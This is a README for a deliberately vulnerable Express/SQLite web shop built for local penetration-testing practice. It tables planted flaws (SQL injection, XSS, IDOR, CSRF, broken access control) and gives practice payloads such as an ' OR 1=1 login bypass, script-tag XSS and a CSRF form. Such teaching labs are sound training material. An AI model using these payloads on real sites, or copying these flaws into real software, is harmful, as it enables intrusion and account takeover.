# VulnShop

VulnShop is a deliberately vulnerable full-stack web application for local cybersecurity learning and penetration testing practice. It is designed for isolated lab use with tools such as Burp Suite, SQLmap, and manual browser testing.

Do not deploy this application to the public internet or use it with real credentials.

## Stack

- Backend: Node.js, Express
- Frontend: EJS templates, simple CSS
- Database: SQLite
- Authentication: session based
- File uploads: local `public/uploads`

## Setup

```bash
npm install
npm start
```

Open [http://localhost:3000](http://localhost:3000).

Reset and reseed the SQLite database:

```bash
npm run seed
```

## Sample Accounts

| Username | Password | Role |
| --- | --- | --- |
| `admin` | `admin123` | admin |
| `alice` | `password123` | user |
| `bob` | `qwerty` | user |
| `charlie` | `letmein` | user |

## Project Structure

```text
src/
  app.js
  server.js
  config/database.js
  controllers/
  database/initDb.js
  middleware/
  models/
  routes/
views/
  partials/
  auth/
  users/
  products/
  orders/
  admin/
public/
  css/
  uploads/
  logs/
data/
```

## Intentional Vulnerabilities

| Category | Location | Notes |
| --- | --- | --- |
| SQL Injection | `POST /login` | `src/models/userModel.js` interpolates username/password into SQL. |
| SQL Injection | `GET /products?q=...` and `GET /api/search?q=...` | `src/models/productModel.js` interpolates search text into SQL. |
| Stored XSS | `POST /products/:id/reviews` | Reviews are stored raw and rendered with unescaped EJS output. |
| Reflected XSS | `GET /products?q=...` | Search query is reflected with unescaped EJS output. |
| IDOR | `GET /orders/:userId`, `GET /api/orders/:userId` | Users can change numeric IDs to access other users' order histories. |
| File Upload | `POST /profile/upload` | Files are saved to `public/uploads` using original names without validation. Uploaded HTML/JS is served directly and can execute in the browser. |
| Broken Authentication | Login/session config | Predictable session IDs, weak secret, no rate limiting, insecure cookie flags. |
| CSRF | `POST /profile/password` | Password change has no CSRF token and trusts `userId` from the body. |
| Broken Access Control | `GET /admin` | Admin link is hidden in the UI, but the route has no server-side admin check. |
| Sensitive Data Exposure | Database/API/logs | Plaintext passwords, `/api/users/:id`, `/debug/logs`, and `public/logs/debug.log`. |

## Practice Targets

Login SQL injection:

```text
Username: ' OR 1=1 -- 
Password: anything
```

Search SQL injection:

```text
/products?q=' OR 1=1 -- 
/api/search?q=' OR 1=1 -- 
```

Reflected XSS:

```text
/products?q=<script>alert('reflected')</script>
```

Stored XSS review:

```html
<script>alert('stored review xss')</script>
```

IDOR:

```text
/orders/1
/orders/2
/api/orders/3
```

Unrestricted upload:

1. Login as any user.
2. Upload a file named `xss.html` containing `<script>alert(document.cookie)</script>`.
3. Visit `/uploads/xss.html`.

CSRF password change proof-of-concept form:

```html
<form action="http://localhost:3000/profile/password" method="POST">
  <input type="hidden" name="userId" value="2">
  <input type="hidden" name="newPassword" value="csrfchanged">
  <button>Submit</button>
</form>
```

## API Endpoints

- `GET /api/products`
- `GET /api/search?q=mug`
- `GET /api/users/:id`
- `GET /api/orders/:userId`

## Notes

Source comments mark vulnerable implementation points with `VULNERABILITY:`. The goal is to make each issue easy to identify, exploit, and then optionally remediate as a learning exercise.
